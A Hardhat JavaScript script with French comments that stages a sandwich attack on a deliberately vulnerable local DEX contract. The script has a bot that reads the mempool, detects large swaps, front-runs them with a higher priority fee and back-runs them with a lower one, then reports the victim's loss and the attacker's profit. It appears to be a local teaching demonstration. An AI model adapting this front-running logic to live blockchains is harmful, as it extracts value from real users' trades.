// Attaque sandwich sur MiniDEXVulnerable, en local uniquement
// Lancer : npx hardhat run scripts/attack-sandwich.js
const { ethers } = require("hardhat");
const m = require("./utils/mempool");

const BOT_AMOUNT = ethers.parseEther("20"); // ETH utilisé par le bot pour acheter
const MIN_VICTIM_AMOUNT = ethers.parseEther("1"); // le bot ignore les petits swaps
const GAS_LIMIT = 200000n;

const tokens = (value) => `${ethers.formatEther(value)} MTK`;

// Le bot ne reçoit que son compte et le DEX public à surveiller.
// Tout ce qu'il sait de la victime vient du mempool.
async function runBot(bot, dex) {
  const target = (await dex.getAddress()).toLowerCase();

  for (const tx of await m.readMempool()) {
    // 1. Garder les gros swaps ETH vers token envoyés au DEX par les autres
    if (tx.to?.toLowerCase() !== target) continue;
    if (tx.from.toLowerCase() === bot.address.toLowerCase()) continue;
    const call = dex.interface.parseTransaction({ data: tx.input, value: tx.value });
    const victimAmount = BigInt(tx.value);
    if (call?.name !== "swapEthForToken" || victimAmount < MIN_VICTIM_AMOUNT) continue;
    console.log(`\n[BOT] Gros swap détecté : ${m.ether(victimAmount)}`);

    // 2. Simuler achat du bot, swap de la victime, puis revente du bot
    const x = await dex.reserveEth();
    const y = await dex.reserveToken();
    const botTokens = await dex.getAmountOut(BOT_AMOUNT, x, y);
    const victimTokens = await dex.getAmountOut(victimAmount, x + BOT_AMOUNT, y - botTokens);
    const ethBack = await dex.getAmountOut(
      botTokens,
      y - botTokens - victimTokens,
      x + BOT_AMOUNT + victimAmount
    );

    // 3. Attaquer seulement si le gain dépasse le coût maximal du gas
    const extra = ethers.parseUnits("5", "gwei");
    const maxFee = m.getMaxFee(tx) + extra;
    const maxGasCost = 2n * GAS_LIMIT * maxFee;
    console.log(`[BOT] Gain prévu avant gas : ${m.ether(ethBack - BOT_AMOUNT)}`);
    console.log(`[BOT] Coût maximal du gas  : ${m.ether(maxGasCost)}`);
    if (ethBack - BOT_AMOUNT <= maxGasCost) throw new Error("Attaque non rentable");

    // 4. Acheter avant la victime (priorité plus haute), revendre après (plus basse).
    // Les deux nonces se suivent, car les deux transactions attendent en même temps.
    const nonce = await ethers.provider.getTransactionCount(bot.address, "pending");
    const buyTx = await dex.connect(bot).swapEthForToken({
      value: BOT_AMOUNT,
      nonce: nonce,
      maxPriorityFeePerGas: m.getPriority(tx) + extra,
      maxFeePerGas: maxFee,
      gasLimit: GAS_LIMIT,
    });
    // gasLimit fixé : l'estimation échouerait, car le bot n'a pas encore les jetons
    const sellTx = await dex.connect(bot).swapTokenForEth(botTokens, {
      nonce: nonce + 1,
      maxPriorityFeePerGas: m.getPriority(tx) / 2n,
      maxFeePerGas: maxFee,
      gasLimit: GAS_LIMIT,
    });
    return { buyTx, sellTx };
  }
  throw new Error("Le bot n'a trouvé aucun gros swap dans le mempool");
}

async function main() {
  await m.checkLocalNetwork();
  const [, victim, bot] = await ethers.getSigners();
  const names = {
    [victim.address.toLowerCase()]: "VICTIME",
    [bot.address.toLowerCase()]: "BOT",
  };

  // Préparation : DEX avec 100 ETH et 100 000 jetons, soit 1 ETH = 1 000 MTK
  const ethReserve = ethers.parseEther("100");
  const tokenReserve = ethers.parseEther("100000");
  const token = await ethers.deployContract("MockToken");
  const dex = await ethers.deployContract("MiniDEXVulnerable", [await token.getAddress()]);
  await token.mint((await ethers.getSigners())[0].address, tokenReserve);
  await token.approve(dex, tokenReserve);
  await dex.addLiquidity(tokenReserve, { value: ethReserve });

  console.log("=== ATTAQUE SANDWICH : MINI DEX ===");
  console.log(`Réserves : ${m.ether(ethReserve)} et ${tokens(tokenReserve)}`);

  // Soldes relevés avant l'approve, pour compter aussi son gas
  const victimEthBefore = await ethers.provider.getBalance(victim);
  const victimTokensBefore = await token.balanceOf(victim);
  const botEthBefore = await ethers.provider.getBalance(bot);
  const botTokensBefore = await token.balanceOf(bot);

  // Le bot prépare son approve à l'avance, avant de voir la victime
  const approveTx = await token.connect(bot).approve(dex, ethers.MaxUint256);

  // Référence : ce que la victime recevrait sans attaque
  const victimAmount = ethers.parseEther("10");
  const expected = await dex.getAmountOut(victimAmount, ethReserve, tokenReserve);

  await m.stopMining();
  try {
    await dex.connect(victim).swapEthForToken({
      value: victimAmount,
      maxPriorityFeePerGas: ethers.parseUnits("2", "gwei"),
      maxFeePerGas: ethers.parseUnits("100", "gwei"),
      gasLimit: GAS_LIMIT,
    });
    await m.printMempool(dex, names);

    const { buyTx, sellTx } = await runBot(bot, dex);
    await m.printMempool(dex, names);

    await m.mineBlock();
    await m.printBlock(dex, names);

    // Résultats, calculés avec les soldes réels
    const victimEthAfter = await ethers.provider.getBalance(victim);
    const victimTokensAfter = await token.balanceOf(victim);
    const botEthAfter = await ethers.provider.getBalance(bot);
    const botTokensAfter = await token.balanceOf(bot);

    console.log("\n--- Soldes avant / après ---");
    console.log(`VICTIME ETH : ${m.ether(victimEthBefore)} / ${m.ether(victimEthAfter)}`);
    console.log(`VICTIME MTK : ${tokens(victimTokensBefore)} / ${tokens(victimTokensAfter)}`);
    console.log(`BOT ETH     : ${m.ether(botEthBefore)} / ${m.ether(botEthAfter)}`);
    console.log(`BOT MTK     : ${tokens(botTokensBefore)} / ${tokens(botTokensAfter)}`);

    const received = victimTokensAfter - victimTokensBefore;
    const loss = expected - received;
    const lossPercent = Number((loss * 10000n) / expected) / 100;
    console.log("\n--- Perte de la victime ---");
    console.log(`Reçu sans attaque : ${tokens(expected)}`);
    console.log(`Reçu avec attaque : ${tokens(received)}`);
    console.log(`Perte             : ${tokens(loss)} (${lossPercent} %)`);

    const profit = botEthAfter - botEthBefore;
    const gas =
      (await m.getGasCost(approveTx.hash)) +
      (await m.getGasCost(buyTx.hash)) +
      (await m.getGasCost(sellTx.hash));
    console.log("\n--- Profit de l'attaquant ---");
    console.log(`Gain avant gas                  : ${m.ether(profit + gas)}`);
    console.log(`Gas (approve + achat + revente) : ${m.ether(gas)}`);
    console.log(`Profit net (gas compris)        : ${m.ether(profit)}`);

    if (profit <= 0n || loss <= 0n) throw new Error("L'attaque a échoué");
  } finally {
    await m.restoreMining();
  }
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
